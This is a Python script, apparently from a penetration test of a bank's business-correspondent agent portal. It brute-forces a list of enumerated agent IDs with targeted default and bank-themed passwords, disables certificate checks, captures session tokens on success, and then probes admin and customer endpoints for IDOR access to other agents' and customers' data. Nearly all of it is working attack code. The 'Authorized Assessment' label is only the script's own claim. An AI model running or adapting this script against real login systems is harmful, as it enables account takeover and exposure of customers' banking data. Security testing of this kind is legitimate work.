#!/usr/bin/env python3
"""BCBF BC Agent Targeted Brute Force - Confirmed Agent IDs
Authorized Assessment - Vulnerable Co-Operative Urban Bank Ltd"""
import requests, urllib3, time, json
from datetime import datetime
urllib3.disable_warnings()

BASE = "https://bcbf.vulnerable.bank.in"
LOGIN = f"{BASE}/bcbf_app/bc/login"
EVD = "evidence/34_agent_brute_force.txt"

HDR = {
    "Content-Type": "application/x-www-form-urlencoded",
    "X-Real-IP": "0.0.0.0",
    "X-Requested-With": "0.0.0.0",
    "Authorization": "",
    "X-channel": "M",
    "X-Mobile-Version": "1000",
    "X-Mobile-Platform": "android",
}

# CONFIRMED BC Agent IDs (return "Invalid Credentials" not "not register")
AGENT_IDS = ["2", "3", "4", "6", "7", "8", "10", "11", "12", "13",
             "15", "16", "17", "18", "20", "21", "22", "23", "24", "25"]

# Targeted password list for banking BC agents
PASSWORDS = [
    # Default patterns
    "123456", "12345678", "password", "password123",
    # Bank-specific
    "vulnerable", "bankname123", "Vulnerable@123", "vulnerablebank",
    "VulnerableBank", "bank123", "Bank@123", "portal123", "Portal@123",
    # Agent-specific defaults (common in Indian banking)
    "Welcome@1", "Welcome1", "welcome", "welcome123",
    "Agent@123", "agent123", "Bcagent@123",
    # Year-based
    "bankname2025", "bankname2026", "Vulnerable@2025", "Vulnerable@2026",
    # Simple
    "admin", "admin123", "test", "test123", "111111", "000000",
    "P@ssw0rd", "Pass@123", "changeme",
    # Vendor defaults
    "vendor123", "Vendor@123", "vendoradmin",
]

lines = []
def log(m): lines.append(m); print(m)

log("=" * 80)
log("EVIDENCE #34 - BC AGENT TARGETED BRUTE FORCE")
log("=" * 80)
log(f"Date: {datetime.now().isoformat()}")
log(f"Target: {LOGIN}")
log(f"BC Agent IDs: {len(AGENT_IDS)} (confirmed via error differentiation)")
log(f"Passwords: {len(PASSWORDS)} per ID")
log(f"Total attempts: {len(AGENT_IDS) * len(PASSWORDS)}")
log("")

sess = requests.Session()
sess.verify = False
successes = []
locked = []
total = 0

for idx, cid in enumerate(AGENT_IDS, 1):
    log(f"\n[{idx}/{len(AGENT_IDS)}] BC Agent ID: {cid}")
    blocked = False

    for pw in PASSWORDS:
        if blocked:
            break
        total += 1
        hdr = dict(HDR)
        hdr["X-dev"] = cid
        data = {
            "customerId": cid,
            "password": pw,
            "isEncrypted": "0",
            "channel": "M",
            "customerIdEncy": "NA",
            "deviceXMLData": "",
        }
        try:
            r = sess.post(LOGIN, headers=hdr, data=data, timeout=15)
            body = r.text[:500].replace("\n", " ")

            if '"response_code":1' in r.text or '"response_code":"1"' in r.text:
                log(f"  [!!!] SUCCESS: {cid}:{pw}")
                log(f"    Response: {body}")
                successes.append((cid, pw, body))
                # Extract token
                try:
                    j = json.loads(r.text)
                    results = j.get("results", [])
                    if results:
                        token = results[0].get("token", "")
                        name = results[0].get("name", "")
                        log(f"    TOKEN: {token[:60]}...")
                        log(f"    NAME: {name}")
                except:
                    pass
                break  # Found valid password, move to next agent
            elif "locked" in r.text.lower() or "blocked" in r.text.lower():
                log(f"  [X] {cid}:{pw} -> LOCKED/BLOCKED")
                log(f"    {body[:200]}")
                locked.append(cid)
                blocked = True
            elif "invalid" in r.text.lower():
                pass  # Expected - wrong password
            elif "not register" in r.text.lower():
                log(f"  [?] {cid} suddenly not registered? {body[:150]}")
                blocked = True
            else:
                log(f"  [?] {cid}:{pw} -> UNUSUAL: {body[:200]}")
        except Exception as e:
            log(f"  [!] {cid}:{pw} -> ERROR: {str(e)[:80]}")
        time.sleep(0.3)

    if not blocked and cid not in [s[0] for s in successes]:
        log(f"  [-] No valid password found for ID={cid}")

# ============================================================
# If we got any successes, test post-auth
# ============================================================
if successes:
    log(f"\n{'=' * 80}")
    log("[POST-AUTH] Testing Authenticated Endpoints")
    log("-" * 60)

    for cid, pw, _ in successes:
        hdr = dict(HDR)
        hdr["X-dev"] = cid
        data = {
            "customerId": cid, "password": pw, "isEncrypted": "0",
            "channel": "M", "customerIdEncy": "NA", "deviceXMLData": "",
        }
        try:
            r = sess.post(LOGIN, headers=hdr, data=data, timeout=15)
            j = json.loads(r.text)
            if j.get("response_code") == 1:
                token = j["results"][0].get("token", "")
                name = j["results"][0].get("name", "")
                log(f"\n  Authenticated as: {name} (ID={cid})")
                log(f"  Token: {token}")

                auth_hdr = {"Authorization": token, "X-Real-IP": "0.0.0.0", "X-channel": "M"}

                # IDOR test - try to access other customer info
                tests = [
                    ("GET", "/bcbf_app/bc/account-details", {"accountNo": cid, "customerId": cid}),
                    ("GET", "/bcbf_app/bc/get-wadh", {}),
                    ("GET", "/bcbf_app/bc/txn-list", {"customerId": cid, "accountNo": cid,
                     "fromDate": "01/01/2025", "toDate": "13/02/2026", "pageNo": "0"}),
                    ("GET", "/bcbf_app/bc/admin/get_app_configuration", {}),
                    ("GET", "/bcbf_app/bc/admin/agents_mapped_customers", {}),
                    ("GET", "/bcbf_app/bc/admin/agent_details", {"agentCode": cid}),
                    # IDOR - try accessing OTHER agent's data
                    ("GET", "/bcbf_app/bc/admin/agent_details", {"agentCode": "001"}),
                    ("GET", "/bcbf_app/bc/admin/get_customer_info", {"accountNo": "1"}),
                ]

                for method, path, params in tests:
                    try:
                        r2 = sess.get(f"{BASE}{path}", params=params, headers=auth_hdr, timeout=15)
                        body2 = r2.text[:500].replace("\n", " ")
                        has_data = r2.status_code == 200 and '"response_code":1' in r2.text
                        tag = "[DATA]" if has_data else f"[{r2.status_code}]"
                        log(f"  {tag} {method} {path} {params}")
                        log(f"    {body2[:300]}")
                    except Exception as e:
                        log(f"  [ERR] {path}: {str(e)[:80]}")
                    time.sleep(0.5)
        except Exception as e:
            log(f"  Re-auth error: {str(e)[:80]}")

log(f"\n{'=' * 80}")
log("SUMMARY")
log("=" * 80)
log(f"Total attempts: {total}")
log(f"Successful: {len(successes)}")
log(f"Locked/Blocked: {len(locked)}")
if successes:
    log("\n[!!!] VALID CREDENTIALS:")
    for cid, pw, _ in successes:
        log(f"  {cid}:{pw}")
if locked:
    log(f"\nLocked accounts: {', '.join(locked)}")
if not successes:
    log("\nNo valid credentials found with tested password list.")
    log("BC Agent accounts have non-default passwords.")
log("=" * 80)

with open(EVD, "w") as f:
    f.write("\n".join(lines))
print(f"\n[+] Saved to {EVD}")
